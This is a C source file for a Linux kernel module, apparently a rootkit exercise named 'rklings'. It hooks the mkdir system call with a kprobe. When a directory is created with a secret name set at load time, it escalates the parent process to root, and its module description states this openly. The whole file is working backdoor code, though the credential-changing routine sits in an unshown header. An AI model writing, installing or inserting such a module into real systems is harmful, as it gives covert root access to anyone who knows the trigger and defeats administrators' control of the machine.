#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include <linux/uaccess.h>
#include <asm/ptrace.h>
#include <linux/slab.h>
#include "creds.h"

static bool active = true;
module_param(active, bool, 0);

static char *trigger = "rklings.e";
module_param(trigger, charp, 0);

struct rk_state {
	bool active;
	char *secret;
};

static struct rk_state *state;

static int on_mkdir(struct kprobe *probe, struct pt_regs *regs)
{
	struct pt_regs *args = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	char name[128];

	if (strncpy_from_user(name, (const char __user *)args->di, sizeof(name)) <= 0)
		return 0;
	if (state->active && strcmp(name, state->secret) == 0)
		rk_escalate_pid(task_ppid_nr(current));
	return 0;
}

static struct kprobe probe = {
	.symbol_name = "__x64_sys_mkdir",
	.pre_handler = on_mkdir,
};

static int rk_init(void)
{
	int error = -ENOMEM;

	state = kzalloc(sizeof(*state), GFP_KERNEL);
	if (!state)
		return error;

	state->secret = kzalloc(strlen(trigger) + 1, GFP_KERNEL);
	if (!state->secret)
		goto free_state;
	memcpy(state->secret, trigger, strlen(trigger) + 1);

	state->active = active;
	error = register_kprobe(&probe);
	if (error)
		goto free_secret;

	pr_info("rklings: loaded, watching for %s\n", state->secret);
	return 0;

free_secret:
	kfree(state->secret);
free_state:
	pr_info("rklings: giving back the state\n");
	kfree(state);
	return error;
}

static void rk_exit(void)
{
	unregister_kprobe(&probe);
	pr_info("rklings: unloaded\n");
	kfree(state->secret);
	kfree(state);
}

module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Gives root on a folder name chosen at load time");
